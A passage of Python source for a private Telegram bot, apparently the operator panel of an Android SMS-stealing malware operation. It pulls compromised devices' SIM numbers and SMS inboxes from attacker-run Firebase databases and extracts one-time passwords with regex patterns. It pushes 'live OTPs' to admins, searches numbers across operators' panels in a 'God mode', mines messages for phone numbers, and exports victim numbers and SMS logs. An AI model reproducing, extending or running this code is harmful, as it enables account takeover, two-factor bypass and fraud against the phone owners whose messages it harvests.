    re.compile(r"OTP[^\d]*(\d{4,8})",        re.IGNORECASE),
    re.compile(r"code[^\d]*(\d{4,8})",       re.IGNORECASE),
    re.compile(r"password[^\d]*(\d{4,8})",   re.IGNORECASE),
    re.compile(r"\b(G-\d{6})\b",             re.IGNORECASE), 
    re.compile(r"\b([A-Z0-9]{5,8})\b",       re.IGNORECASE), 
    re.compile(r"\b(\d{6})\b"),
    re.compile(r"\b(\d{4})\b"),
]

def extract_otp(text: str) -> Optional[str]:
    for pat in OTP_PATTERNS:
        m = pat.search(text)
        if m: return m.group(1)
    return None

def parse_battery(val) -> int:
    if isinstance(val, (int, float)): return int(val)
    if isinstance(val, str):
        digits = re.sub(r"\D", "", val)
        return int(digits) if digits else 0
    return 0

def parse_status_str(val) -> str:
    if not val: return "offline"
    return "online" if str(val).lower() == "online" else "offline"

def parse_status_bool(val) -> str:
    return "online" if val is True else "offline"

def sms_date(sms: dict) -> str:
    date_str = sms.get("date") or sms.get("receivedDate") or sms.get("recivedDate")
    if date_str: return date_str
    if sms.get("timestamp"):
        try:
            ts = float(sms["timestamp"])
            if ts > 1e11: ts /= 1000
            return datetime.fromtimestamp(ts).strftime("%d %b %Y %I:%M %p")
        except: pass
    return "N/A"

def seen_key(device_id: str, k: str) -> str:
    return f"{device_id}/{k}"

def user_display(info: dict) -> str:
    name = info.get("name", "Unknown")
    uname = info.get("username", "")
    return f"{name} (@{uname})" if uname else name

# ═══════════════════════════════════════════════════════
#  DATA CLASSES
# ═══════════════════════════════════════════════════════

PAGE_SIZE = 20

class Device:
    __slots__ = (
        "id", "name", "status", "battery", "timestamp",
        "numbers", "device_info", "sms_path", "base_url", "db_tag"
    )
    def __init__(self, id, name, status, battery, timestamp, numbers, device_info, sms_path, base_url, db_tag):
        self.id = id
        self.name = name
        self.status = status
        self.battery = battery
        self.timestamp = timestamp
        self.numbers = numbers
        self.device_info = device_info
        self.sms_path = sms_path
        self.base_url = base_url
        self.db_tag = db_tag

# ═══════════════════════════════════════════════════════
#  FIREBASE DATA FETCHERS 
# ═══════════════════════════════════════════════════════

async def fetch_db_data(tag: str, url: str) -> list[Device]:
    devices_list = []
    added_set = set()
    try:
        root_keys, sim_all, device_info_all, user_data_all, clients_all = await asyncio.gather(
            fb_keys("", url), fb_get("All_Users/simDetails", url), fb_get("All_Users/Data/DeviceInfo", url),
            fb_get("user_data", url), fb_get("clients", url)
        )
        if sim_all and isinstance(sim_all, dict):
            info_all = device_info_all or {}
            for dev_id, sim in sim_all.items():
                if dev_id in added_set: continue
                added_set.add(dev_id)
                info = info_all.get(dev_id) or {}
                nums = extract_all_nums(sim, info)
                model = info.get("DeviceModel") or info.get("Brand") or f"Device-{dev_id[:6]}"
                devices_list.append(Device(
                    id=dev_id, name=model, status=parse_status_str(info.get("Status")),
                    battery=parse_battery(info.get("Battery")), timestamp=int(info.get("currentTimeMillis") or 0),
                    numbers=nums, device_info=f"Model: {model}\nBrand: {info.get('Brand','')}\nAndroid: {info.get('AndroidVersion','')}\nDevice ID: {dev_id}",
                    sms_path=f"All_Users/sms/{dev_id}", base_url=url, db_tag=tag
                ))
        if user_data_all and isinstance(user_data_all, dict):
            for dev_id, data in user_data_all.items():
                if dev_id in added_set: continue
                if not isinstance(data, dict): continue
                added_set.add(dev_id)
                nums = extract_all_nums(data)
                devices_list.append(Device(
                    id=dev_id, name=data.get("d_name") or f"Device-{dev_id[:6]}",
                    status=parse_status_str(data.get("status")), battery=parse_battery(data.get("battery")),
                    timestamp=int(data.get("timestamp") or 0), numbers=nums,
                    device_info=data.get("Device_info") or f"Device ID: {dev_id}",
                    sms_path=f"user_sms/{dev_id}", base_url=url, db_tag=tag
                ))
        if clients_all and isinstance(clients_all, dict):
            for dev_id, client in clients_all.items():
                if dev_id in added_set: continue
                if not isinstance(client, dict): continue
                
                sim_list = client.get("sims", [])
                s1 = sim_list[0] if isinstance(sim_list, list) and len(sim_list) > 0 else {}
                s2 = sim_list[1] if isinstance(sim_list, list) and len(sim_list) > 1 else {}
                
                nums = extract_all_nums(client, s1, s2)
                
                if not nums and not client.get("modelName"): continue
                added_set.add(dev_id)
                model = client.get("modelName") or f"Device-{dev_id[:6]}"
                devices_list.append(Device(
                    id=dev_id, name=model, status=parse_status_bool(client.get("status")),
                    battery=parse_battery(client.get("battery")), timestamp=0, numbers=nums,
                    device_info=f"Model: {model}\nProvider: {client.get('service_provider','')}\nAndroid: {client.get('androidV','')}\nDevice ID: {dev_id}",
                    sms_path=f"All_Users/sms/{dev_id}", base_url=url, db_tag=tag
                ))
    except Exception: pass
    return devices_list

async def get_all_devices(bot_token: str, chat_id: int = 0, users_db: dict = None) -> list[Device]:
    if users_db is None: users_db = {}
    dbs_to_check = list(DATABASES.keys())
    for i, g_url in enumerate(SETTINGS.get("global_panels", [])):
        dbs_to_check.append(f"G_{i}")
    
    for uid, uinfo in all_users.items():
        if uid in ADMIN_IDS:
            for i, _ in enumerate(get_user_dbs(uinfo)):
                dbs_to_check.append(f"U_{uid}_{i}")

    devices = []
    for tag in dbs_to_check:
        devices.extend(GLOBAL_DEVICE_CACHE.get(tag, []))

    unique_devices = []
    seen_ids = set()
    seen_numbers = set()

    for d in devices:
        if d.id in seen_ids:
            continue
        seen_ids.add(d.id)

        if d.numbers:
            new_nums = [num for num in d.numbers if num not in seen_numbers]
            if not new_nums:
                continue 
            d.numbers = new_nums 
            seen_numbers.update(new_nums)
        
        unique_devices.append(d)

    dev_list = unique_devices
    dev_list.sort(key=lambda d: (0 if d.status == "online" else 1, 0 if len(d.numbers) > 0 else 1, -d.timestamp))
    return dev_list

async def get_device_sms(device: Device, limit: int = SMS_LIMIT) -> list[dict]:
    data = await fb_get(device.sms_path, device.base_url)
    if not data: return []
    entries = [{"_key": k, **v} for k, v in data.items() if isinstance(v, dict)]
    entries.sort(key=lambda s: int(s.get("timestamp") or 0), reverse=True)
    return entries[:limit]

# ═══════════════════════════════════════════════════════
#  MESSAGE BUILDERS & UI
# ═══════════════════════════════════════════════════════

def get_reply_menu(chat_id: int) -> ReplyKeyboardMarkup:
    users_db = all_users
    user_spam_active = users_db.get(chat_id, {}).get("global_spam", False)
    spam_btn = "Global Spam: ON" if user_spam_active else "Global Spam: OFF"

    keys = [
        [KeyboardButton("Devices List"), KeyboardButton("Search Number (God)")],
        [KeyboardButton("Scan Hidden Devices"), KeyboardButton("Recent SMS")],
        [KeyboardButton("Add Panel"), KeyboardButton("Select Panel")],
        [KeyboardButton("Admin Panel"), KeyboardButton("Super Admin")],
        [KeyboardButton(spam_btn)]
    ]
    return ReplyKeyboardMarkup(keys, resize_keyboard=True)

def device_label(d: Device) -> str:
    if d.numbers: return " & ".join(d.numbers)
    return f"{d.name} ({d.id[:8]})"

def device_list_header(devices: list[Device], page: int = 0) -> str:
    online  = sum(1 for d in devices if d.status == "online")
    offline = len(devices) - online
    total_pages = max(1, (len(devices) + PAGE_SIZE - 1) // PAGE_SIZE)
    return (
        f"OTP PANEL PRO (PRIVATE)\n━━━━━━━━━━━━━━━━━━\nOnline: {online}   Offline: {offline}\n"
        f"Total: {len(devices)} Devices\nPage {page + 1} of {total_pages}\n━━━━━━━━━━━━━━━━━━\nSelect a number below:"
    )

def device_list_keyboard(devices: list[Device], page: int = 0) -> InlineKeyboardMarkup:
    total_pages = max(1, (len(devices) + PAGE_SIZE - 1) // PAGE_SIZE)
    page        = max(0, min(page, total_pages - 1))
    start       = page * PAGE_SIZE
    page_devs   = devices[start : start + PAGE_SIZE]
    rows = []

    def _btn(d: Device) -> InlineKeyboardButton:
        tag  = f"[{d.db_tag}] "
        icon = "🟢" if d.status == "online" else "🔴"
        if d.numbers:
            lbl = f"{icon} {tag}{d.numbers[0]}"
            if len(d.numbers) > 1: lbl += f" & {d.numbers[1]}"
        else:
            lbl = f"{icon} {tag}{d.name} ({d.id[:6]})"
        return InlineKeyboardButton(lbl, callback_data=f"sel:{d.id}")

    for d in page_devs: rows.append([_btn(d)])

    nav = []
    if page > 0: nav.append(InlineKeyboardButton("Prev", callback_data=f"pg:{page - 1}"))
    nav.append(InlineKeyboardButton(f"{page + 1}/{total_pages}", callback_data="noop"))
    if page < total_pages - 1: nav.append(InlineKeyboardButton("Next", callback_data=f"pg:{page + 1}"))
    rows.append(nav)
    rows.append([InlineKeyboardButton("Refresh", callback_data="home"), InlineKeyboardButton("Online Only", callback_data="online")])
    rows.append([InlineKeyboardButton("Close", callback_data="close_msg")])
    return InlineKeyboardMarkup(rows)

def online_only_keyboard(devices: list[Device]) -> InlineKeyboardMarkup:
    online = [d for d in devices if d.status == "online"]
    rows = []
    if online:
        for d in online:
            tag = f"[{d.db_tag}] "
            if d.numbers:
                lbl = f"🟢 {tag}{d.numbers[0]}"
                if len(d.numbers) > 1: lbl += f" & {d.numbers[1]}"
            else:
                lbl = f"🟢 {tag}{d.name} ({d.id[:6]})"
            rows.append([InlineKeyboardButton(lbl, callback_data=f"sel:{d.id}")])
    else:
        rows.append([InlineKeyboardButton("No devices online", callback_data="noop")])
    rows.append([InlineKeyboardButton("Refresh", callback_data="online"), InlineKeyboardButton("All Numbers", callback_data="pg:0")])
    rows.append([InlineKeyboardButton("Close", callback_data="close_msg")])
    return InlineKeyboardMarkup(rows)

def format_sms_block(sms: dict, num_label: str) -> tuple[str, Optional[str]]:
    body   = sms.get("body") or sms.get("message") or sms.get("text") or ""
    otp    = extract_otp(body)
    date   = sms_date(sms)
    sim    = sms.get("sim_number") or ""
    sender = sms.get("sender") or "Unknown"
    lines  = []
    if otp: lines.append(f"OTP: {otp}")
    lines.append(f"From: {sender}\nDate: {date}")
    if sim: lines.append(f"SIM: {sim}")
    lines.append(f"Number: {num_label}\n\nMessage: {body}")
    return "\n".join(lines), otp

def auto_forward_msg(sms: dict, num_label: str) -> str:
    body   = sms.get("body") or sms.get("message") or sms.get("text") or ""
    otp    = extract_otp(body)
    date   = sms_date(sms)
    sim    = sms.get("sim_number") or ""
    sender = sms.get("sender") or "Unknown"
    
    if otp:
        sim_line = f"│ SIM : {sim}\n" if sim else ""
        return f"NEW OTP RECEIVED\n━━━━━━━━━━━━━━━━━━\n│ OTP : {otp}\n│ Number : {num_label}\n│ From : {sender}\n│ Date : {date}\n{sim_line}━━━━━━━━━━━━━━━━━━\n{body}"
    return f"NEW SMS RECEIVED\n━━━━━━━━━━━━━━━━━━\nNumber : {num_label}\nFrom : {sender}\nDate : {date}\n━━━━━━━━━━━━━━━━━━\n{body}"

def device_action_keyboard(dev_id: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("View All Messages", callback_data=f"msgs:{dev_id}"), InlineKeyboardButton("Device Info", callback_data=f"info:{dev_id}")],
        [InlineKeyboardButton("Disconnect & Back", callback_data="home")],
    ])

def admin_panel_text(bot_token: str) -> str:
    users_db = all_users
    total    = len(users_db)
    total_otps = sum(u.get("otp_count", 0) for u in users_db.values())
    
    text = f"ADMIN PANEL (Private)\n━━━━━━━━━━━━━━━━━━\nTotal Users    : {total}\nTotal OTP Views: {total_otps}\n"
    text += f"━━━━━━━━━━━━━━━━━━\nUpdated: {datetime.now().strftime('%d %b %Y %I:%M %p')}"
    return text

def admin_keyboard(bot_token: str) -> InlineKeyboardMarkup:
    keys = [
        [InlineKeyboardButton("Add Global Panel", callback_data="sa_add_global_panel")],
        [InlineKeyboardButton("View User Panels", callback_data="sa_view_user_panels")],
        [InlineKeyboardButton("Export Online Numbers", callback_data="sa_export_numbers")], 
        [InlineKeyboardButton("Download SMS Logs (.txt)", callback_data="sa_download_logs")],
        [InlineKeyboardButton("Refresh", callback_data="admin_refresh"), InlineKeyboardButton("Close", callback_data="close_msg")]
    ]
    return InlineKeyboardMarkup(keys)

async def safe_edit(query, text, reply_markup=None, parse_mode=None, disable_web_page_preview=False):
    try:
        await query.edit_message_text(text, reply_markup=reply_markup, parse_mode=parse_mode, disable_web_page_preview=disable_web_page_preview)
    except BadRequest as e:
        if "not modified" not in str(e).lower(): tlog(f"Edit Message Error: {e}")
    except Exception as e:
        tlog(f"Safe Edit Unexpected Error: {e}")

# ═══════════════════════════════════════════════════════
#  TELEGRAM COMMAND HANDLERS (STRICT ACCESS CONTROL)
# ═══════════════════════════════════════════════════════

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id  = update.effective_chat.id
    bot_token = ctx.bot.token
    
    if chat_id not in ADMIN_IDS:
        await update.message.reply_text("You do not have access to this private bot. 🚫")
        return

    users_db = all_users
    user = update.effective_user
    user_focus.setdefault(bot_token, {}).pop(chat_id, None)

    chats_registry.setdefault(bot_token, set()).add(chat_id)
    text = f"OTP PANEL (PRIVATE ADMIN EDITION)\n━━━━━━━━━━━━━━━━━━\nWelcome Master {user.first_name}!\nSystem is connected and Auto Message is ON. Live OTPs will arrive automatically."
    await update.message.reply_text(text, reply_markup=get_reply_menu(chat_id))

# ═══════════════════════════════════════════════════════
#  CALLBACK QUERY HANDLER (STRICT ACCESS CONTROL)
# ═══════════════════════════════════════════════════════

async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    query   = update.callback_query
    data    = query.data or ""
    chat_id = query.message.chat_id
    bot_token = ctx.bot.token

    if chat_id not in ADMIN_IDS:
        await query.answer("You do not have access to this private bot. 🚫", show_alert=True)
        return

    await query.answer()
    users_db = all_users

    try:
        if data == "noop": return
        if data == "close_msg":
            try: await query.message.delete()
            except: pass
            return

        if data.startswith("set_panel:"):
            panel_type = data.split(":")[1]
            users_db.setdefault(chat_id, {})["selected_panel"] = panel_type
            save_user(chat_id)
            await safe_edit(query, f"PANEL UPDATED\n━━━━━━━━━━━━━━━━━━\nAapka panel ab {panel_type} par set ho gaya hai.\nAb 'Devices List' open karein.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Close", callback_data="close_msg")]]))
            return

        if data == "sa_add_global_panel":
            pending_action[chat_id] = {"action": "sa_set_global_panel"}
            await safe_edit(query, "ADD GLOBAL PANEL\n━━━━━━━━━━━━━━━━━━\nApna Firebase URL (ya multiple URLs enter se separate karke) bhejein.\n\nCancel: /cancel", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_refresh")]]))
            return

        if data == "sa_view_user_panels":
            msg_text = "USERS CUSTOM PANELS\n━━━━━━━━━━━━━━━━━━\n\n"
            for uid, uinfo in users_db.items():
                dbs = get_user_dbs(uinfo)
                if dbs:
                    msg_text += f"User: {uid}\n"
                    for db in dbs: msg_text += f"{db}\n"
                    msg_text += "\n"
            if msg_text == "USERS CUSTOM PANELS\n━━━━━━━━━━━━━━━━━━\n\n":
                msg_text += "Koi custom panel nahi mila."
            if len(msg_text) > 4000: msg_text = msg_text[:4000] + "\n...[Truncated]"
            await safe_edit(query, msg_text, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back", callback_data="admin_refresh")]]))
            return

        if data == "sa_export_numbers":
            devices = await get_all_devices(bot_token, chat_id, users_db)
            online_nums = []
            for d in devices:
                if d.status == "online":
                    online_nums.extend(d.numbers)
                    
            if not online_nums:
                await query.answer("Filhal koi bhi number online nahi hai.", show_alert=True)
                return
                
            file_path = os.path.join(SYS_DIR, "Online_Numbers.txt")
            unique_online = set(online_nums)
            with open(file_path, "w", encoding="utf-8") as f:
                f.write("\n".join(unique_online))
            await ctx.bot.send_document(
                chat_id=chat_id, 
                document=open(file_path, "rb"), 
                filename="Active_Online_Numbers.txt", 
                caption=f"Total Active Unique Numbers: {len(unique_online)}"
            )
            return

        if data == "sa_download_logs":
            if not os.path.exists(SMS_LOG_FILE):
                await query.answer("Log file abhi tak bani nahi hai.", show_alert=True)
                return
            await ctx.bot.send_document(chat_id=chat_id, document=open(SMS_LOG_FILE, "rb"), filename="Master_SMS_Log.txt", caption="Master SMS Database Log")
            return

        if data == "sa_backup":
            await save_data_async()
            await query.answer("Database forcefully backed up!", show_alert=True)
            return

        if data == "sa_broadcast":
            pending_action[chat_id] = {"action": "broadcast_msg"}
            await safe_edit(query, "GLOBAL BROADCAST\n\nType the message you want to broadcast below:\n\nCancel: /cancel", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="close_msg")]]))
            return

        if data == "admin_refresh":
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            await safe_edit(query, admin_panel_text(bot_token), reply_markup=admin_keyboard(bot_token))
            return

        if data == "home":
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            pending_action.pop(chat_id, None)
            devices = await get_all_devices(bot_token, chat_id, users_db)
            await safe_edit(query, device_list_header(devices, 0), reply_markup=device_list_keyboard(devices, 0))
            return

        if data.startswith("pg:"):
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            page = int(data[3:])
            devices = await get_all_devices(bot_token, chat_id, users_db)
            await safe_edit(query, device_list_header(devices, page), reply_markup=device_list_keyboard(devices, page))
            return

        if data == "online":
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            devices = await get_all_devices(bot_token, chat_id, users_db)
            await safe_edit(query, f"ONLINE NUMBERS\n━━━━━━━━━━━━━━━━━━\nClick a number to connect:", reply_markup=online_only_keyboard(devices))
            return

        if data.startswith("cp:"):
            await query.answer(f"OTP: {data[3:]}", show_alert=True)
            return

        if data.startswith("sel:"):
            dev_id = data[4:]
            devices = await get_all_devices(bot_token, chat_id, users_db)
            device = next((d for d in devices if d.id == dev_id), None)
            if not device:
                await query.answer("Device not found!", show_alert=True)
                return
            
            user_focus.setdefault(bot_token, {})[chat_id] = dev_id
            label = device_label(device)
            status = "Online" if device.status == "online" else "Offline"
            bat = f"{bat_emoji(device.battery)} {device.battery}%"
            text = f"CONNECTED TO DEVICE\n━━━━━━━━━━━━━━━━━━\nNumber  : {label}\nStatus  : {status}\nBattery : {bat}\nServer  : {device.db_tag}\n━━━━━━━━━━━━━━━━━━\nYou are now receiving LIVE OTPs for this number. Click Disconnect to stop."
            await safe_edit(query, text, reply_markup=device_action_keyboard(dev_id))
            return

        if data.startswith("msgs:"):
            dev_id = data[5:]
            devices = await get_all_devices(bot_token, chat_id, users_db)
            device = next((d for d in devices if d.id == dev_id), None)
            
            if not device:
                await query.answer("Device not found in active list!", show_alert=True)
                return
            
            user_focus.setdefault(bot_token, {})[chat_id] = dev_id
            label = device_label(device)
            smss  = await get_device_sms(device)
            
            back_btn = InlineKeyboardButton("Back to Home", callback_data="home")
            
            if not smss:
                await safe_edit(query, f"{label}\n\nKoi SMS nahi mili.", reply_markup=InlineKeyboardMarkup([[back_btn]]))
                return
                
            header = f"ALL MESSAGES INBOX (SMS & OTP)\n━━━━━━━━━━━━━━━━━━\nNumber: {label}\nShowing: {len(smss)} messages\n━━━━━━━━━━━━━━━━━━\n\n"
            body_parts, otp_buttons, has_otp = [], [], False
            
            for sms in smss:
                block, otp = format_sms_block(sms, label)
                body_parts.append(block)
                if otp:
                    has_otp = True
                    otp_buttons.append([InlineKeyboardButton(f"Copy OTP: {otp}", callback_data=f"cp:{otp}")])
            
            if has_otp: 
                users_db.setdefault(chat_id, {})["otp_count"] = users_db.get(chat_id, {}).get("otp_count", 0) + 1
                save_user(chat_id)
                
            full_text = header + ("\n━━━━━━━━━━━━━━━━━━\n\n").join(body_parts)
            if len(full_text) > 4000: full_text = full_text[:4000] + "\n\n...[more SMS available]"
            otp_buttons.append([back_btn])
            await safe_edit(query, full_text, reply_markup=InlineKeyboardMarkup(otp_buttons))
            return

        if data.startswith("info:"):
            dev_id = data[5:]
            devices = await get_all_devices(bot_token, chat_id, users_db)
            device = next((d for d in devices if d.id == dev_id), None)
            if not device:
                await query.answer("Device not found!", show_alert=True)
                return
            
            user_focus.setdefault(bot_token, {})[chat_id] = dev_id
            label = device_label(device)
            status = "Online" if device.status == "online" else "Offline"
            bat = f"{bat_emoji(device.battery)} {device.battery}%"
            text = f"DEVICE DETAILS\n━━━━━━━━━━━━━━━━━━\nNumber  : {label}\nStatus  : {status}\nBattery : {bat}\nServer  : {device.db_tag}\n"
            for i, num in enumerate(device.numbers, 1): text += f"SIM {i}   : {num}\n"
            if device.device_info: text += f"\n{device.device_info}\n"
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("View Messages", callback_data=f"msgs:{dev_id}"), InlineKeyboardButton("Back", callback_data=f"sel:{dev_id}")],
                [InlineKeyboardButton("Disconnect & Back",  callback_data="home")],
            ])
            await safe_edit(query, text, reply_markup=kb)
            return

    except Exception as e:
        tlog(f"Callback error [{data}]: {e}")
        try: await query.answer("An error occurred, please try again.", show_alert=True)
        except: pass

# ═══════════════════════════════════════════════════════
#  TEXT MESSAGE HANDLER (STRICT ACCESS CONTROL)
# ═══════════════════════════════════════════════════════

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    text    = (update.message.text or "").strip()
    bot_token = ctx.bot.token

    if chat_id not in ADMIN_IDS:
        await update.message.reply_text("You do not have access to this private bot. 🚫")
        return

    users_db = all_users
    if is_spamming(chat_id): return

    if text.startswith("Add Panel"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        pending_action[chat_id] = {"action": "set_personal_db"}
        await update.message.reply_text("ADD CUSTOM PANEL\n━━━━━━━━━━━━━━━━━━\nApne sabhi Firebase URLs bhejein (enter daba kar naye line me likhein):\n\nCancel: /cancel")
        return

    if text.startswith("Global Spam"):
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        current_state = users_db.get(chat_id, {}).get("global_spam", False)
        users_db[chat_id]["global_spam"] = not current_state
        save_user(chat_id)
        
        new_state = "ON" if not current_state else "OFF"
        if new_state == "ON":
            await update.message.reply_text("GOD MODE ENABLED!\n\nAb aapko saare default panels aur saare users ke personal panels se sabhi SMS/OTPs lagatar yahan milenge.", reply_markup=get_reply_menu(chat_id))
        else:
            await update.message.reply_text(f"Global Spam Mode is now OFF.", reply_markup=get_reply_menu(chat_id))
        return

    if text == "Super Admin":
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("Add Global Panel", callback_data="sa_add_global_panel")],
            [InlineKeyboardButton("Force Backup DB", callback_data="sa_backup")],
            [InlineKeyboardButton("View User Panels", callback_data="sa_view_user_panels")],
            [InlineKeyboardButton("Export Online Numbers", callback_data="sa_export_numbers")],
            [InlineKeyboardButton("Download SMS Logs (.txt)", callback_data="sa_download_logs")],
            [InlineKeyboardButton("Close", callback_data="close_msg")]
        ])
        await update.message.reply_text("SUPER ADMIN MENU\nChoose an advanced option:", reply_markup=kb)
        return

    if text == "Devices List":
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        pending_action.pop(chat_id, None)
        devices = await get_all_devices(bot_token, chat_id, users_db)
        await update.message.reply_text(device_list_header(devices, 0), reply_markup=device_list_keyboard(devices, 0))
        return

    if text == "Select Panel":
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        kb = [
            [InlineKeyboardButton("All Panels", callback_data="set_panel:ALL")],
            [InlineKeyboardButton("Default Panels (Server)", callback_data="set_panel:DEFAULT")],
            [InlineKeyboardButton("My Custom Panels", callback_data="set_panel:CUSTOM")],
            [InlineKeyboardButton("Close", callback_data="close_msg")]
        ]
        await update.message.reply_text("PANEL SELECTION\n━━━━━━━━━━━━━━━━━━\nAap kaunse panels se devices dekhna chahte hain? Niche select karein:", reply_markup=InlineKeyboardMarkup(kb))
        return

    if text == "Search Number (God)":
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        pending_action[chat_id] = {"action": "search_number"}
        await update.message.reply_text("SEARCH NUMBER (GOD MODE)\n━━━━━━━━━━━━━━━━━━\nType the number you want to find below. Multiple numbers allowed (like 919876543210 9876543210):\n\nCancel: /cancel")
        return

    if text == "Scan Hidden Devices":
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        wait_msg = await update.message.reply_text("Scanning devices without numbers for hidden numbers...\n\nChecking last 20 messages for each device, please wait...")
        
        devices = await get_all_devices(bot_token, 0, users_db)
        target_devices = [d for d in devices if not d.numbers]
        
        if not target_devices:
            await wait_msg.edit_text("Sabhi devices me already numbers linked hain. Koi hidden number wala device nahi mila.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Close", callback_data="close_msg")]]))
            return
            
        results = []
        kb = []
        phone_pattern = re.compile(r"(?<!\d)([6-9]\d{9})(?!\d)")
        
        found_count = 0
        for d in target_devices[:50]: 
            smss = await get_device_sms(d, limit=20)
            found_nums = set()
            sample_sms = ""
            for sms in smss:
                body = sms.get("body") or sms.get("message") or sms.get("text") or ""
                matches = phone_pattern.findall(body)
                for m in matches:
                    found_nums.add(m)
                    if not sample_sms:
                        sample_sms = body[:40].replace('\n', ' ') + "..."
            
            if found_nums:
                found_count += 1
                results.append(f"Device: {d.name} ({d.id[:6]})\nPossible Nums: {', '.join(found_nums)}\nSMS: {sample_sms}\n")
                if len(kb) < 90: 
                    kb.append([InlineKeyboardButton(f"View Inbox: {list(found_nums)[0][:5]}...", callback_data=f"msgs:{d.id}")])
                    
        if found_count == 0:
            await wait_msg.edit_text("Scanning complete. Last 20 messages me koi 10-digit number nahi mila.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Home", callback_data="home")]]))
            return
            
        kb.append([InlineKeyboardButton("Back to Home", callback_data="home")])
        results_text = "DEEP SCAN RESULTS\n━━━━━━━━━━━━━━━━━━\n\n" + "\n".join(results)
        if len(results_text) > 4000: results_text = results_text[:4000] + "\n\n...[Truncated]"
        
        await wait_msg.edit_text(results_text, reply_markup=InlineKeyboardMarkup(kb))
        return

    if text == "Recent SMS":
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        await update.message.reply_text("Yeh feature recent numbers list karne ke liye hai. Ise admin panel aur devices ke through access karein.")
        return

    if text == "Admin Panel":
        user_focus.setdefault(bot_token, {}).pop(chat_id, None)
        await update.message.reply_text(admin_panel_text(bot_token), reply_markup=admin_keyboard(bot_token))
        return

    if text.lower() in ("/cancel", "cancel"):
        if chat_id in pending_action:
            pending_action.pop(chat_id)
            await update.message.reply_text("Action cancelled.", reply_markup=get_reply_menu(chat_id))
        else:
            await update.message.reply_text("No pending action to cancel.")
        return

    state = pending_action.get(chat_id)
    if not state: return

    action = state.get("action")
    
    if action == "sa_set_global_panel":
        pending_action.pop(chat_id)
        urls = [line.strip() for line in text.split() if line.strip().startswith("http")]
        if not urls:
            await update.message.reply_text("Koi valid URL nahi mili. Kripya http/https se start hone wali link daalein.")
            return
            
        global_list = SETTINGS.get("global_panels", [])
        global_list.extend(urls)
        SETTINGS["global_panels"] = global_list
        save_settings()
        await update.message.reply_text(f"SUCCESS! {len(urls)} panels Global Default list me add ho gaye hain.")
        return

    if action == "set_personal_db":
        urls = [line.strip() for line in text.split() if line.strip().startswith("http")]
        if not urls:
            await update.message.reply_text("Invalid URL. Starting with http/https bhejein.")
            return
            
        pending_action.pop(chat_id)
        expiry_time = time.time() + (86400 * 365) # 1 Year for admin
        
        for custom_url in urls:
            new_entry = {"url": custom_url, "expiry": expiry_time}
            users_db.setdefault(chat_id, {}).setdefault("custom_dbs", []).append(new_entry)
        
        kb = [
            [InlineKeyboardButton("Run Own Panel Only", callback_data="set_panel:CUSTOM")],
            [InlineKeyboardButton("Run Pre-existing Only", callback_data="set_panel:DEFAULT")],
            [InlineKeyboardButton("Run Both Panels", callback_data="set_panel:ALL")]
        ]
        await update.message.reply_text(f"{len(urls)} Personal Firebase URLs bulk me add ho gaye!\n\nAb choose karein ki aapko kaunsa panel chalana hai:", reply_markup=InlineKeyboardMarkup(kb))
        return

    if action == "search_number":
        pending_action.pop(chat_id)
        search_terms = [re.sub(r"\D", "", t) for t in text.replace(",", " ").split() if len(re.sub(r"\D", "", t)) >= 4]
        
        if not search_terms:
            await update.message.reply_text("Enter at least 4 digits to search.")
            return
            
        wait_msg = await update.message.reply_text("Searching across all global and user databases...")
        devices = await get_all_devices(bot_token, 0, users_db)
        
        found_devs = []
        for d in devices:
            for term in search_terms:
                if any(term in num for num in d.numbers):
                    found_devs.append(d)
                    break
        
        if not found_devs:
            await wait_msg.edit_text("No matching numbers found in any panel.", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Close", callback_data="close_msg")]]))
            return
            
        if len(found_devs) == 1:
            device = found_devs[0]
            user_focus.setdefault(bot_token, {})[chat_id] = device.id
            label = device_label(device)
            smss  = await get_device_sms(device)
            
            back_btn = InlineKeyboardButton("Back to Home", callback_data="home")
            
            if not smss:
                await wait_msg.edit_text(f"{label}\n\nKoi SMS nahi mili.", reply_markup=InlineKeyboardMarkup([[back_btn]]))
                return
                
            header = f"ALL MESSAGES INBOX (SMS & OTP)\n━━━━━━━━━━━━━━━━━━\nNumber: {label}\nShowing: {len(smss)} messages\n━━━━━━━━━━━━━━━━━━\n\n"
            body_parts, otp_buttons, has_otp = [], [], False
            
            for sms in smss:
                block, otp = format_sms_block(sms, label)
                body_parts.append(block)
                if otp:
                    has_otp = True
                    otp_buttons.append([InlineKeyboardButton(f"Copy OTP: {otp}", callback_data=f"cp:{otp}")])
            
            if has_otp: 
                users_db.setdefault(chat_id, {})["otp_count"] = users_db.get(chat_id, {}).get("otp_count", 0) + 1
                save_user(chat_id)
                
            full_text = header + ("\n━━━━━━━━━━━━━━━━━━\n\n").join(body_parts)
            if len(full_text) > 4000: full_text = full_text[:4000] + "\n\n...[more SMS available]"
            otp_buttons.append([back_btn])
            await wait_msg.edit_text(full_text, reply_markup=InlineKeyboardMarkup(otp_buttons))
            return
            
        rows = []
        for d in found_devs[:10]:
            tag  = f"[{d.db_tag}] "
            icon = "🟢" if d.status == "online" else "🔴"
            lbl = f"{icon} {tag}{' & '.join(d.numbers)}"
